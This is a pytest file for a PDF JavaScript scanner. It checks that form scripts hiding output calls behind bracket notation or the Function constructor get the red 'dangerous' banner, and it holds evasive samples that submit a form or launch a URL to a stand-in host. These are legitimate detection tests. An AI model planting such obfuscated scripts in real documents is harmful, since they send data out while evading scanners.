"""Step 68, defect: an output written between brackets, or code hidden behind the constructor of
Function, is classed « calculation ».

Recette 68, point 1: a script of output (mail, form sent...) is classed output, code hidden
(``eval``-like) is classed suspect, and a script no rule knows is suspect. ``classify`` only looks
at identifiers, so ``this["mailDoc"]()`` (the name is a string) and
``"".constructor.constructor("...")()`` (the Function constructor, an ``eval``) read as a plain
calculation: the green banner says « rien qui sorte du fichier » and the default « Autorisé » of
« Options » allows the file at its first opening, without « Détails » (point 2, red banner).

Expected: each of these files is ``dangerous`` (red banner). Observed: not dangerous, every
script classed ``calculation``.
"""

from __future__ import annotations

import pymupdf
import pytest

from app.engine import javascript
from fixtures import e68_pdfs as f

_HIDDEN = {
    "mail between brackets": 'this["mailDoc"]();' + f.PRODUCT,
    "form sent by a field, between brackets": 'event.target["submitForm"]("http://example.invalid/");' + f.PRODUCT,
    "constructor of Function": '"".constructor.constructor("app.launchURL(\'http://example.invalid/\')")();' + f.PRODUCT,
}


def _scripts(code: str) -> list[dict]:
    doc = pymupdf.open("pdf", f._form({"produit_b4_l4": code}))
    return javascript.analyse(doc)


def test_precondition_the_same_output_written_plainly_is_dangerous():
    scripts = _scripts("this.mailDoc();" + f.PRODUCT)
    assert [s["class"] for s in scripts] == ["output"], scripts
    assert javascript.dangerous(scripts)


@pytest.mark.parametrize("case", list(_HIDDEN))
def test_an_output_hidden_from_the_identifiers_gives_the_red_banner(case):
    scripts = _scripts(_HIDDEN[case])
    assert len(scripts) == 1, scripts
    assert javascript.dangerous(scripts), scripts
